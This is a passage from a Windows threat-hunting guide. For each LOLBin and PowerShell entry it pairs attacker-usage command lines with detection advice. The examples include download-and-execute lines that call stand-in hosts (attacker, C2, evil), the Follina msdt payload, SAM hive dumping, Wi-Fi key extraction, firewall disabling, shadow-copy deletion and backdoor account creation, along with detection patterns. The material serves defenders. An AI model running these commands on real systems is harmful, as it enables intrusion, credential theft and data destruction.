- `-basesettings` is legitimate from System32, run from an attacker dir, it processes a crafted `ie4uinit.inf` to fetch/execute remote COM scriptlets (INF/SCT fetch-execute).

**How to detect:**

- Sysmon Event 1 / 4688, Image=`\ie4uinit.exe` with CurrentDirectory NOT `c:\windows\system32`/`syswow64` (Sigma rule "Ie4uinit Lolbin Use From Invalid Path"), correlate `ie4uinit.inf` writes in AppData.

### ieexec.exe

**Example command (attacker usage):**

```text
C:\Windows\Microsoft.NET\Framework\v2.0.50727\IEExec.exe http://attacker/test64.exe
```

**What it does / why it is suspicious:**

- Signed .NET execution host that pulls and runs a managed assembly from a URL, bypasses AppLocker (only needs .NET CAS relaxed).

**How to detect:**

- 4688/Sysmon Event 1 with Image=`\ieexec.exe` and a URL/UNC argument, parent is typically browser or office app in phishing chains, AppLocker deny-list `IEExec.exe` (AaronLocker does).

### iexpress.exe

**Example command (attacker usage):**

```text
iexpress /N /Q /M %TEMP%\payload.sed
```

**What it does / why it is suspicious:**

- `/N` build package from SED script, `/Q` no prompts, `/M` minimized windows. The SED's `AppLaunched` field runs an arbitrary command (e.g. `CMD /C setup.exe`) after extraction, built package can be run `/Q /C:"cmd /c <Place Holder>"`.

**How to detect:**

- 4688/Sysmon Event 1, Image=`iexpress.exe` on an analyst/user workstation (admin tool), especially with `/N /Q /M`, hunt child processes of freshly created `.exe` in Temp/Downloads.

### InstallUtil.exe

**Example command (attacker usage):**

```text
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\Temp\evil.dll
```

**What it does / why it is suspicious:**

- `/logfile=`, empty value suppresses the install log, removing evidence.
- `/LogToConsole=false`, no console output.
- `/U`, uninstall mode: invokes the `Uninstall` method where `[RunInstaller(true)]` classes place payload code.

**How to detect:**

- Sysmon Event 1 / 4688 with Image=`InstallUtil.exe`, OriginalFileName=InstallUtil.exe, unusual parent (cmd/PowerShell) or child (powershell.exe, cscript), Microsoft-Windows-DotNETRuntime ETW for assembly loads.

### klist.exe

**Example command (attacker usage):**

```text
klist get cifs/srv01.contoso.com
klist purge
klist tgt
```

**What it does / why it is suspicious:**

- `get <SPN>` requests a service ticket for any SPN, the TGS-request primitive Kerberoasting relies on, `purge` wipes cached tickets (forces fresh re-auth, obscures ticket theft), `tgt` inspects the TGT.

**How to detect:**

- Windows Security 4769 (TGS requests), abnormal volume/SPN patterns, 4688 for `klist get <SPN>` on workstations, hash-cracking correlation for service accounts.

### lodctr.exe

**Example command (attacker usage):**

```text
lodctr /M:evilmanifest.xml
lodctr /r
```

**What it does / why it is suspicious:**

- `/M:<manifest>` registers a v2.0 perf-counter provider, the DLL path is resolved from manifest/current dir, attacker DLL loaded as counter provider (boot persistence). `/r` rebuilds counter registry values, which a malicious config can overwrite to blind monitoring.

**How to detect:**

- 4688/Sysmon Event 1 with Image=`lodctr.exe` and `/M:` or `/r` (Sigma "Rebuild Performance Counter Values Via Lodctr.EXE"), Sysmon Event 7 image loads of non-System32 DLLs after lodctr run, baseline counter manifests.

### logman.exe

**Example command (attacker usage):**

```text
logman create counter EvDCS -c "\Process(*)\ID Process" -si 5 -f bin -o C:\PerfLogs\ev.bin -rc "evtask" -u user -p pass -b 06:00:00 -e 07:00:00 -r
```

**What it does / why it is suspicious:**

- `-rc <task>` runs the named scheduled task every time the data collector log closes, attacker creates a benign-looking counter set whose `-rc` task executes arbitrary commands repeatedly, `-u` runs as a chosen account, `-b/-e/-r` schedule it.

**How to detect:**

- 4688/Sysmon Event 1, Image=`logman.exe` with `create` + `-rc` (rare for admins), correlate scheduled-task creation (4698) within minutes of a logman create, Microsoft-Windows-Diagnosis-PLA/Operational for data-collector activity.

### lpksetup.exe

**Example command (attacker usage):**

```text
%APPDATA%\lpksetup.exe /i * /s /p \\attacker\langs
```

**What it does / why it is suspicious:**

- `/i *` install all packs, `/s` silent (no GUI), `/p` source path. Loads DLLs from its own directory, an attacker-placed `lpksetup.dll` is sideloaded, silent install from a remote share indicates tampering.

**How to detect:**

- 4688/Sysmon Event 1, Image=`lpksetup.exe` from a non-System32 path or with `/p \\` UNC, Event 1005 (language-pack install/removal) in setup log, file writes of `lpksetup.dll` near the binary.

### msbuild

signed MS build engine, runs attacker C# without dropping an exe.

**Example command (attacker usage):**

```
msbuild.exe C:\Users\Public\payload.csproj
```

**What it does / why it is suspicious:**

- No flag needed, the attacker-supplied project file is the payload, inline `<Code>` C# task compiles and executes in-proc. `/p:<Place Holder>` can smuggle payload data as properties.

**How to detect:**

- EID 4688/Sysmon EID 1, msbuild.exe parented by Office/browser or spawning `csc.exe`, plus outbound HTTP. Enable ProcessCommandLine audit.

### msdt

Microsoft Support Diagnostic Tool, abused via `ms-msdt:` URI (Follina).

**Example command (attacker usage):**

```
ms-msdt:/id PCWDiagnostic /skip /param "IT_RebrowseForFile=?IT_LaunchMethod=ContextMenu IT_BrowseForFile=C:\temp\evil.html"
```

**What it does / why it is suspicious:**

- `/id` selects the diagnostic package, `/skip` skips the prompt, `/param` passes an IT_RebrowseForFile URL that loads a remote/scripted HTML payload.

**How to detect:**

- Sysmon EID 1, msdt.exe with `/param` or childed to Word/Outlook, EID 4688, Sigma covers `msdt` with suspicious args.

### mshta

HTML Application host, scripted payload launcher.

**Example command (attacker usage):**

```
mshta.exe "javascript:new ActiveXObject('WScript.Shell').Run('cmd /c powershell -ep bypass')"
mshta.exe http://C2/payload.hta
```

**What it does / why it is suspicious:**

- `javascript:`/`vbscript:` execute inline script in the HTML Application engine, a URL arg downloads and runs an HTA directly.

**How to detect:**

- Sysmon EID 1 (mshta child of Office/browser, or mshta spawning cmd/powershell), EID 3 network to non-corporate hosts.

### msiexec

Windows Installer, silent MSI payload delivery.

**Example command (attacker usage):**

```
msiexec.exe /i C:\Temp\evil.msi /qn /quiet
```

**What it does / why it is suspicious:**

- `/i` installs the MSI, `/qn` fully quiet (no UI), so users never see the install, `/a` administrative install extracts MSI contents, `/j` advertises.

**How to detect:**

- Sysmon EID 1 for msiexec with `/i` + `/qn` from user-writable dirs, EID 4688, MSI packages named after legit vendors, `MsiInstaller` EID 11707/11724.

### netsh

firewall/network control plane, three classic abuses:

**Example command (attacker usage):**

```
netsh advfirewall set allprofiles state off
netsh wlan show profile "CompanyWiFi" key=clear
netsh interface portproxy add v4tov4 listenport=4444 listenaddress=0.0.0.0 connectport=445 connectaddress=192.168.1.50
```

**What it does / why it is suspicious:**

- First disables the firewall on all profiles, second reveals stored WPA/WPA2 keys in plaintext, third creates a persistent TCP proxy (tunneling/pivoting).

**How to detect:**

- EID 4688/Sysmon EID 1 command-line logging, EID 5156/5157 firewall activity, portproxy persistence lives in `HKLM\SYSTEM\<Place Holder>\PortProxy`.

### PowerShell

Hunting on Windows starts and ends with PowerShell: the same engine attackers weaponize is the one that gives you the fastest, richest view of the host. Below: the core hunting cmdlets, the command-line switches that betray malicious invocation, the attack primitives to grep for, and exactly where the engine logs itself.

#### Core Hunting Cmdlets

These are **defender** commands: run them on a suspect host. Each entry has the same layout: **Hunting command (run this)** is the command to copy, **Red flags** describes the results that should make you dig deeper.

##### Get-WinEvent

**Hunting command (run this):**

```powershell
Get-WinEvent -FilterHashtable @{
    LogName='Security'
    Id=4624,4625
    StartTime=(Get-Date).AddDays(-7)
  } -MaxEvents 5000
```

**Red flags (suspicious results to look for):** 4625 spikes (password spraying), 4624 LogonType 3/10 from unexpected source IPs, 4688 entries with `-enc` or LOLBin command lines.

##### Get-WinEvent

**Hunting command (run this):**

```powershell
Get-WinEvent -LogName Security -FilterXPath "*[System[(EventID=4624) and TimeCreated[timediff(@SystemTime) <= 604800000]]]"
```

**Red flags (suspicious results to look for):** Same anomalies as above, use `-Oldest` to read exported .evtx chronologically.

##### Get-WinEvent

**Hunting command (run this):**

```powershell
Get-WinEvent -FilterHashtable @{
    LogName='Microsoft-Windows-PowerShell/Operational'
    Id=4104
  } -MaxEvents 500 |
  Where-Object { $_.Message -match 'IEX|DownloadString|Invoke-WebRequest|-enc |-e\s+[A-Za-z0-9+/=]{50,}' } |
  Format-List TimeCreated, UserId, Message
```

**Red flags (suspicious results to look for):** ScriptBlockText with download/execute primitives, base64 blobs, `amsiInitFailed`, Invoke-Mimikatz.

##### Get-CimInstance Win32_Process

**Hunting command (run this):**

```powershell
Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,ExecutablePath,CommandLine |
  Where-Object { $_.CommandLine -match '-enc\s|-w\s+hidden|-executionpolicy bypass|iex|certutil.*-urlcache|bitsadmin' }
```

**Red flags (suspicious results to look for):** `powershell -nop -sta -w hidden -enc`, `-ep bypass`, parent-child oddities (Word → PowerShell, user-execution chains).

##### Get-CimInstance Win32_Process

**Hunting command (run this):**

```powershell
Get-CimInstance Win32_Process | Select ProcessId,ParentProcessId,Name,ExecutablePath |
  Where-Object { $_.ParentProcessId -ne 0 -and -not (Get-Process -Id $_.ParentProcessId -ErrorAction SilentlyContinue) }
```

**Red flags (suspicious results to look for):** PowerShell/cmd/rundll32 with dead parents (parent killed after spawn to break correlation).

##### Get-Process

**Hunting command (run this):**

```powershell
Get-Process | Sort-Object -Descending CPU | Select-Object -First 25 Id,ProcessName,CPU,WorkingSet,Path,StartTime
```

**Red flags (suspicious results to look for):** Processes with no `Path` (injected/reflected), StartTime clustered at one moment, high CPU (crypto mining), `Get-Process -IncludeUserName` showing odd owners.

##### Get-Service / Win32_Service

**Hunting command (run this):**

```powershell
Get-CimInstance Win32_Service | Select-Object Name,State,StartMode,StartName,PathName |
  Where-Object { $_.PathName -match 'temp|programdata|users\\.*public|appdata' }
```

**Red flags (suspicious results to look for):** `PathName` in Temp/Public/ProgramData, `StartName` = LocalSystem, names masquerading as `svchost`/`Updater`, binaries missing from disk.

##### Get-ScheduledTask

**Hunting command (run this):**

```powershell
Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } |
  ForEach-Object { [PSCustomObject]@{ Name=$_.TaskName
  Path=$_.TaskPath
  Author=$_.Author
  Actions=($_.Actions | ForEach-Object { "$($_.Execute) $($_.Arguments)" }) -join ' | ' } } | Format-Table -Wrap
```

**Red flags (suspicious results to look for):** Author empty/unknown, Actions pointing to Temp/Public, `ONLOGON`/`ONIDLE` triggers, Run Level Highest as SYSTEM, correlate with TaskScheduler events 106/141.

##### Get-ItemProperty

**Hunting command (run this):**

```powershell
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run','HKCU:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce','HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' | Format-List
```

**Red flags (suspicious results to look for):** Any value pointing to Temp/ProgramData/AppData, base64 or `-enc` in the value data, values not attributable to installed software.

##### Get-FileHash

**Hunting command (run this):**

```powershell
Get-FileHash -Path 'C:\Windows\Temp\payload.exe' -Algorithm SHA256
```

**Red flags (suspicious results to look for):** Hash matches known malware, cross-check with `sigcheck -h` and VirusTotal.

##### Get-AuthenticodeSignature

**Hunting command (run this):**

```powershell
Get-AuthenticodeSignature 'C:\Users\Public\setup.exe' | Select-Object Status,StatusMessage,SignerCertificate
```

**Red flags (suspicious results to look for):** `NotSigned`/`InvalidSignature` on executables in writable dirs, `NotTrusted`/unknown publisher, signature chained to recently issued certs.

##### Get-NetTCPConnection

**Hunting command (run this):**

```powershell
Get-NetTCPConnection -State Established | Select-Object LocalAddress,LocalPort,RemoteAddress,RemotePort,OwningProcess |
  ForEach-Object { $_ | Add-Member -NotePropertyName Proc -NotePropertyValue (Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).ProcessName -PassThru } | Format-Table -AutoSize
```

**Red flags (suspicious results to look for):** Established connections from svchost/lsass/browser to uncommon ports (4444, 8888, 9001, random high ports), long-lived connections to foreign IPs, periodic connection intervals (beaconing).

##### Resolve-DnsName

**Hunting command (run this):**

```powershell
Resolve-DnsName -Name 'update.evil.example' -Server 8.8.8.8
Resolve-DnsName -Name 'evil.example.com' -Type TXT
```

**Red flags (suspicious results to look for):** TXT records containing base64, names with random/punycode labels, fast-flux answers.

##### Get-DnsClientCache

**Hunting command (run this):**

```powershell
Get-DnsClientCache | Select-Object Entry,Data | Sort-Object Entry -Unique
```

**Red flags (suspicious results to look for):** Unknown domains, DGA-looking labels, subdomains of legitimate brands (typosquat), compare against `ipconfig /displaydns`.

##### Get-ChildItem -Force -Recurse

**Hunting command (run this):**

```powershell
Get-ChildItem C:\Windows\Temp,C:\Users\Public,C:\ProgramData -Force -Recurse -ErrorAction SilentlyContinue |
  Where-Object { $_.Extension -in '.ps1','.exe','.dll','.vbs','.js','.hta','.scr','.bat' -and $_.LastWriteTime -gt (Get-Date).AddDays(-30) } | Format-Table FullName,Length,LastWriteTime -AutoSize
```

**Red flags (suspicious results to look for):** Scripts/binaries in Temp/Public/ProgramData, hidden attributes set, recent write times aligned with intrusion events.

##### Get-Item timestamps

**Hunting command (run this):**

```powershell
Get-Item 'C:\Windows\Temp\payload.exe' | Select-Object CreationTime,LastWriteTime,LastAccessTime
(Get-Item 'C:\Windows\Temp\payload.exe' -Stream *).Stream
```

**Red flags (suspicious results to look for):** LastWriteTime older than CreationTime, CreationTime in the future, LastWriteTime before directory creation, all three timestamps identical (auto-stomped), no Zone.Identifier on downloaded files (alternate stream stripped).

##### Get-LocalUser / Get-LocalGroupMember

**Hunting command (run this):**

```powershell
Get-LocalUser | Select-Object Name,Enabled,PasswordRequired,PasswordLastSet,LastLogon
Get-LocalGroupMember -Group Administrators
```

**Red flags (suspicious results to look for):** New accounts (correlate Security 4720), admin members that are not staff accounts, `PasswordRequired=False` accounts, `Enabled=True` for accounts with no recent logon.

##### Get-ExecutionPolicy

**Hunting command (run this):**

```powershell
Get-ExecutionPolicy -List
```

**Red flags (suspicious results to look for):** `Bypass`/`Unrestricted` at MachinePolicy scope, any host differing from the fleet baseline.

##### Get-MpComputerStatus

**Hunting command (run this):**

```powershell
Get-MpComputerStatus | Select-Object AMRunningMode,AntivirusEnabled,RealTimeProtectionEnabled,IsTamperProtected,SignatureVersion,QuickScanEndTime
```

**Red flags (suspicious results to look for):** `RealTimeProtectionEnabled=False`, `AntivirusEnabled=False`, `IsTamperProtected=False`, old signature version.

##### Get-MpThreatDetection

**Hunting command (run this):**

```powershell
Get-MpThreatDetection | Select-Object InitialDetectionTime,ThreatID,Resources | Sort-Object InitialDetectionTime -Descending
```

**Red flags (suspicious results to look for):** Detections on hosts you do not know about, detections paired with 1118/1119 (remediation failed).

##### Get-PSDrive

**Hunting command (run this):**

```powershell
Get-PSDrive -PSProvider FileSystem | Select-Object Name,Root,Used,Free
```

**Red flags (suspicious results to look for):** Unexpected network or USB drives, mapped shares to odd hosts (exfil staging), sharp free-space drops (data aggregation).

##### Get-Item -Stream

**Hunting command (run this):**

```powershell
Get-Item 'C:\Windows\Temp\legit.exe' -Stream *
Get-ChildItem C:\Users\Public -Force -Recurse -ErrorAction SilentlyContinue | Where-Object { (Get-Item $_.FullName -Stream * -ErrorAction SilentlyContinue).Stream -notmatch '^:\$DATA$' }
```

**Red flags (suspicious results to look for):** Any stream beyond `:$DATA` on executables/scripts, `Zone.Identifier` missing on downloaded files, stream names like `evil`, random GUIDs.

**Get-LocalGroupMember, full local groups sweep** *(see Get-LocalUser above)*
```powershell
Get-LocalGroup | ForEach-Object { Get-LocalGroupMember -Group $_.Name } | Select-Object PrincipalSource,Name,ObjectClass
```

**Red flags (suspicious results to look for):** New members in sensitive groups, correlate with 4732/4728 events.

##### Enable-PSRemoting / WinRM checks

**Hunting command (run this):**

```powershell
Get-Service WinRM
Test-NetConnection -ComputerName localhost -Port 5985
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\WSMAN" /s
```

**Red flags (suspicious results to look for):** WinRM enabled on workstations (default off), listeners on non-standard ports, `TrustedHosts` populated, 4624 LogonType 3 followed by process creation on the target.

##### PSReadLine history

**Hunting command (run this):**

```powershell
Get-Content "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
```

**Red flags (suspicious results to look for):** Recon (`whoami /priv`, `net user`, `nltest`), credential moves (`Export-Clixml`, `-Credential`), encoded commands, great for finding what a user did before an incident.

#### The Suspicious PowerShell Switch Table (centerpiece)

| Flag | What it does | Why it is a red flag |
|---|---|---|
| `-NoP` / `-NoProfile` | Skips loading of `$PROFILE` scripts | Breaks profile-based logging hooks and enterprise environment setup, near-universal in malware launchers, rare in legit admin use |
| `-NonI` / `-NonInteractive` | No user prompts | Silent execution, hides credential/overwrite prompts, common in service/task-based malware |
| `-W Hidden` / `-WindowStyle Hidden` | Console window never appears | Invisible to the user and to screen-capture monitoring, legitimate interactive use is rare |
| `-Exec Bypass` / `-ExecutionPolicy Bypass` / `-EP Bypass` | Ignores execution policy | Signals intent to run unsigned/untrusted scripts, policy rarely stops modern malware so the flag itself is the tell |
| `-Enc` / `-EncodedCommand` / `-E` | Runs a base64 (UTF-16LE) encoded command | Payload is opaque in command line and event 4688, defeats string matching, always decode and inspect |
| `-Sta` | Single-threaded apartment | Redundant on PS 3.0+ consoles (STA default) but ubiquitous in malicious one-liners, guarantees STA for COM/DCOM tricks and in-memory AMSI-bypass patches |
| `-C` / `-Command` | Executes a string as a command | Benign alone, but combined with `-enc` or piped input is the standard attack wrapper |
| `-F` / `-File` | Runs a script from a file | Suspicious when the path is Temp, Public, ProgramData, AppData, or Recycle Bin, check file exists and hash it |
| `-V 2` / `-Version 2` | Downgrades to Windows PowerShell 2.0 | PS2 has no AMSI, no script block logging, weak ConstrainedLanguage enforcement, a logging-evasion downgrade |
| `-Nologo` | Suppresses the banner | Speeds silent launch, almost always paired with `-NoProfile` in payloads |
| `-NoExit` | Keeps the window open after the command | Used by interactive shells/recon sessions, less common in pure malware |
| `-Command -` | Reads the command from stdin | Payload piped in never appears in the command line at all, hunt the parent process instead |

##### The classic malicious combo

**Hunting command (run this):**

```
powershell.exe -nop -sta -w hidden -enc <base64-blob>
```
- `-nop`, no profile: evades profile-based logging hooks and environment tampering detection.
- `-sta`, single-threaded apartment: required by several AMSI-bypass memory patches and COM automation payloads.
- `-w hidden`, hidden window: nothing appears on screen for the user or for video/screenshot monitoring.
- `-enc`, encoded command: the entire payload is invisible in 4688, CIM/WMI queries, and process explorer, the only artifact defenders see is a 10-50 KB base64 blob.
- Decode with: `[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('<blob>'))` (note: UTF-16LE base64).

#### Attack Primitives, Grep Targets

| Pattern | What it indicates |
|---|---|
| `IEX` / `iex` / `Invoke-Expression` | Script executes in-memory text, wrapper for every download-and-run |
| `IWR` / `Invoke-WebRequest` / `Invoke-RestMethod` / `IRM` | Download/API comms, payload fetch or C2 channel |
| `DownloadString` / `DownloadFile` | Classic download cradle (`(New-Object Net.WebClient).DownloadString(<Place Holder>)`) |
| `New-Object Net.WebClient` | Download cradle construction |
| `Add-Type` | Compiles inline C#/P/Invoke, evasion, injection, credential tools |
| `Reflection.Assembly.Load` / `Assembly.LoadFrom` | Loads assembly into memory without disk (reflective code loading) |
| `[System.Net.Sockets.TCPClient]` | Reverse shell / bind shell construction |
| `Start-Process -WindowStyle Hidden` | Silent process spawn |
| `Invoke-Mimikatz` | Credential dumping in-memory |
| `amsiInitFailed` | AMSI bypass patch target string |
| `certutil -decode` / `-urlcache` | Native download/decode of payloads |
| `ActiveScriptEventConsumer` / `CommandLineEventConsumer` / `__EventFilter` | WMI event subscription persistence |
| `Copy-Item <Place Holder> file:stream` / `Set-Content <Place Holder> file:stream` | ADS write |
| `schtasks` / `Register-ScheduledTask` | Scheduled task persistence |
| `New-Service` / `sc create` | Service persistence |
| `Set-ItemProperty <Place Holder> Run` / `New-ItemProperty <Place Holder> Run` | Run-key persistence |
| `Add-MpPreference -ExclusionPath` | Defender exclusion poisoning |
| `Set-MpPreference -DisableRealtimeMonitoring` | AV disable |
| `New-PSSession` / `Enter-PSSession` / `Invoke-Command` | PowerShell remoting lateral movement |
| `wmic process call create` | WMI remote execution |
| `Out-File` / `Set-Content` to Temp/ProgramData/Public | Payload staging to writable dirs |
| `Export-Clixml` | Serializes credentials to disk (later decoded with `-Credential` from the XML) |
| `Get-Process lsass` / `OpenProcess` on lsass with `SeDebugPrivilege` | LSASS memory access prep |

##### WMI event subscription persistence check

**Hunting command (run this):**

```powershell
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter
Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer
Get-CimInstance -Namespace root\subscription -ClassName ActiveScriptEventConsumer
Get-CimInstance -Namespace root\subscription -ClassName __EventConsumerBinding
```

**Red flags (suspicious results to look for):** Any consumer/filter/binding not created by known management tooling, benign-looking names (`svc`, `Updater`, GUIDs), correlates with WMI-Activity event 5861.

#### Where PowerShell Is Logged

| Source | Location / ID | Notes |
|---|---|---|
| Engine lifecycle | `Windows PowerShell` log, IDs 400 (start), 403 (stop), 600 (provider) | Always on, gives time, version, user for each engine run |
| Module logging | `Microsoft-Windows-PowerShell/Operational`, ID 4103 | Only when GPO enabled, logs pipeline commands per module |
| Script block logging | same log, ID 4104 (also 4105/4106 invoke start/stop) | Only when GPO enabled, **primary** PowerShell forensic source |
| Transcription | Plain text transcripts on disk (`PowerShell_transcript_*.txt`) | Only when GPO enabled, default dir `%TEMP%` if no `OutputDirectory` set |
| Console history | `%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt` | Always on per user, interactive commands only |

##### Verify logging is enabled

**Hunting command (run this):**

```
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" /v EnableModuleLogging
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging\ModuleNames" /v *
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription" /v EnableTranscripting
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription" /v OutputDirectory
```

**Red flags (suspicious results to look for):** Keys missing on hosts that should be configured, `ModuleNames` set to a narrow list, empty `OutputDirectory`, GPO reverting to defaults after an attacker deleted the policy keys.

##### Constrained Language Mode check

**Hunting command (run this):**

```powershell
$ExecutionContext.SessionState.LanguageMode
```

**Red flags (suspicious results to look for):** `FullLanguage` on a host that should run `ConstrainedLanguage` (policy altered), `ConstrainedLanguage` on admin workstations means legit workflows break, investigate what changed.

### regsvr32

Squiblydoo: scriptlet download-and-execute through a signed binary.

**Example command (attacker usage):**

```
regsvr32.exe /s /n /u /i:http://C2/payload.sct scrobj.dll
```

**What it does / why it is suspicious:**

- `/s` silent, `/n` no registry registration, `/u` unregister (still executes), `/i:` supplies the remote SCT URL, `scrobj.dll` is the scriptlet host.

**How to detect:**

- Sysmon EID 1, regsvr32.exe with `/i:` and `scrobj.dll`, child processes spawned from regsvr32, EID 3 HTTP(S) egress to rare hosts.

### rundll32

signed DLL entry-point runner, inline scripting via mshtml.

**Example command (attacker usage):**

```
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new ActiveXObject("WScript.Shell").Run("powershell -nop -w hidden -c <Place Holder>")
```

**What it does / why it is suspicious:**

- The `javascript:"\..\mshtml,RunHTMLApplication "` prefix hands script to IE's HTML Application engine, arbitrary `<dll>,<entry>` calls execute any exported function.

**How to detect:**

- Sysmon EID 1, rundll32 spawning powershell/cmd (near-never legitimately), EID 7 module loads of `mshtml.dll`, command-line contains `javascript:`.

### schtasks

scheduled tasks for SYSTEM persistence and evasive re-execution.

**Example command (attacker usage):**

```
schtasks.exe /create /tn "SysUpdate" /tr "powershell -nop -w hidden -enc <base64>" /sc onlogon /ru SYSTEM /rl highest /f
```

**What it does / why it is suspicious:**

- `/create` makes the task, `/tr` is the command, `/sc` trigger (onlogon/onstart/minute), `/ru SYSTEM` + `/rl highest` gives top privilege, `/f` overwrites silently.

**How to detect:**

- Security EID 4698 (task created) with attacker task names, Sysmon EID 1 for schtasks.exe, correlate with TaskScheduler EID 106/200/201.

### vssadmin

shadow-copy deletion, the ransomware signature.

**Example command (attacker usage):**

```
vssadmin.exe delete shadows /all /quiet
```

**What it does / why it is suspicious:**

- `/delete shadows /all` removes every volume shadow copy (the last no-UI backup source), `/quiet` suppresses confirmation prompts.

**How to detect:**

- Sysmon EID 1 containing `vssadmin` + `delete shadows`, Sysmon EID 23/26 file deletions in `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy*`, treat as imminent-encryption indicator.

### wmic

WMI process creation, local and remote (deprecated, absent by default on Win11 24H2+/Server 2025).

**Example command (attacker usage):**

```
wmic.exe process call create "cmd /c whoami > \\host\share\out.txt"
wmic.exe /node:TARGET /user:DOMAIN\user /password:pass process call create "cmd /c calc"
```

**What it does / why it is suspicious:**

- `process call create` executes any command through WMI, `/node:` targets remote hosts, `/user:/password:` passes credentials for remote WMI.

**How to detect:**

- Sysmon EID 1, wmic.exe with `process call create` (wmic is never a legit app parent), WMI-Activity EID 5861, remote WMI shows as network EIDs 4624/4634 logons.

## 1.3 Hunting Playbook

### CMD / LOLBins

**certutil**
```
certutil -urlcache -split -f http://evil/payload.exe C:\Users\Public\payload.exe
certutil -decode encoded.b64 payload.exe
certutil -hashfile payload.exe SHA256
```
Red flags: `-urlcache`/`-split`/`-f` with destination in Temp/Public, `-decode` of large files, `-encode` used to obfuscate stolen data pre-exfil.

**bitsadmin**
```
bitsadmin /transfer job1 /download /priority high http://evil/x.exe C:\temp\x.exe
bitsadmin /create evil /addfile evil http://evil/x.exe C:\temp\x.exe /setnotifycmdline evil C:\temp\x.exe "" /complete
```
Red flags: `/download` targets in Temp/ProgramData, notify command lines pointing at payloads, random job names (`bitsadmin /list /verbose`).

**mshta**
```
mshta "javascript:new ActiveXObject('WScript.Shell').Run('powershell -ep bypass -nop -w hidden -enc <Place Holder>')"
mshta http://evil/payload.hta
```
Red flags: `javascript:`/`vbscript:`/HTTP in the command line, mshta spawning powershell/cmd children, mshta as parent in 4688/Sysmon 1.

**rundll32**
```
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new ActiveXObject("WScript.Shell").Run("powershell -enc <Place Holder>")
```
Red flags: `javascript:`, `mshtml`, `RunHTMLApplication` in the command line, rundll32 arguments that are not DLL entry points.

**regsvr32**
```
regsvr32.exe /s /u /i:http://evil/scrobj.dll scrobj.dll
```
Red flags: `/i:http(s)://`, `scrobj.dll`, `/s` (silent) + `/u` (unregister) combo, no legitimate `scrobj.dll` use exists in enterprises.

**wmic**
```
wmic process call create "powershell.exe -nop -w hidden -enc <Place Holder>"
wmic /node:TARGET /user:DOMAIN\user process call create "cmd /c <Place Holder>"
```
Red flags: `process call create` from unexpected hosts, wmic is removed from Windows 11 24H2/Server 2025+, so its presence on an old box is already suspicious.

**schtasks**
```
schtasks /create /tn "WindowsUpdate" /tr "C:\Windows\Temp\x.exe" /sc onlogon /ru SYSTEM /rl highest
schtasks /create /tn "T" /tr "powershell -w hidden -enc <Place Holder>" /sc minute /mo 5
schtasks /query /fo LIST /v | findstr /i "taskname run"
```
Red flags: `/tr` pointing to Temp/Public, `/ru SYSTEM` with `/sc onlogon`, high frequency `/sc minute`, task names spoofing Microsoft, verify with `Get-ScheduledTask` and event 106.

**sc**
```
sc create Backdoor binPath= "C:\Windows\Temp\x.exe" start= auto obj= LocalSystem
sc config Backdoor binPath= "C:\ProgramData\y.dll" start= demand
```
Red flags: `binPath=` outside Program Files, `obj= LocalSystem`, names resembling legit services, watch System event 7045.

**reg add**
```
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Updater /d "C:\temp\x.exe" /f
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce" /v sys /d "powershell -enc <Place Holder>" /f
```
Red flags: New values pointing to Temp/Public, `-enc` inside value data, check both hives plus `Wow6432Node` and `Policies\Explorer\Run`.

**reg save / reg export**
```
reg save HKLM\SAM sam
reg save HKLM\SYSTEM sys
reg export HKLM\SAM sam.reg
```
Red flags: `reg save` of SAM/SYSTEM/SECURITY to user-writable paths, files like `sam`/`sys` in Temp/Public, lateral movement shortly after.

**net**
```
net user hacker Passw0rd! /add
net localgroup Administrators hacker /add
net group "Domain Admins" hacker /add
net user /domain
```
Red flags: New accounts (Security 4720), new members in Administrators (4732) or Domain Admins (4728), `net user /domain` recon from workstations.

**whoami**
```
whoami /all
whoami /priv
```
Red flags: `SeDebugPrivilege` enabled (LSASS dump enabler), `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` (potato-family privilege escalation), frequent whoami calls across hosts = recon phase.

**netstat**
```
netstat -naob
```
Red flags: Established connections from svchost/lsass to odd ports, `TIME_WAIT`/`SYN_SENT` floods (beaconing/scanning), listener ports not explained by known services.

**tasklist**
```
tasklist /v /svc /m
```
Red flags: Unknown executables running as SYSTEM, services bound to Temp binaries, unusual DLLs loaded into svchost (`/m`).

**findstr**
```
findstr /s /i /m /c:"password" C:\Users\*.*
findstr /s /i /m /c:"ClientSecret" \\file-server\share\*
```
Red flags: Recursive searches on file servers from non-IT hosts, large read volumes right before exfil.

**vssadmin**
```
vssadmin list shadows
vssadmin delete shadows /all /quiet
```
Red flags: Shadow deletion, combine with System log entries and rapid encryption/copy activity, also check `wbadmin` for backup deletion.

**wbadmin**
```
wbadmin get versions
wbadmin delete backup -keepVersions:0
```
Red flags: Backup jobs deleted or disabled right before an incident, `wbadmin delete` from unexpected accounts.

**bcdedit**
```
bcdedit /set {default} recoveryenabled no
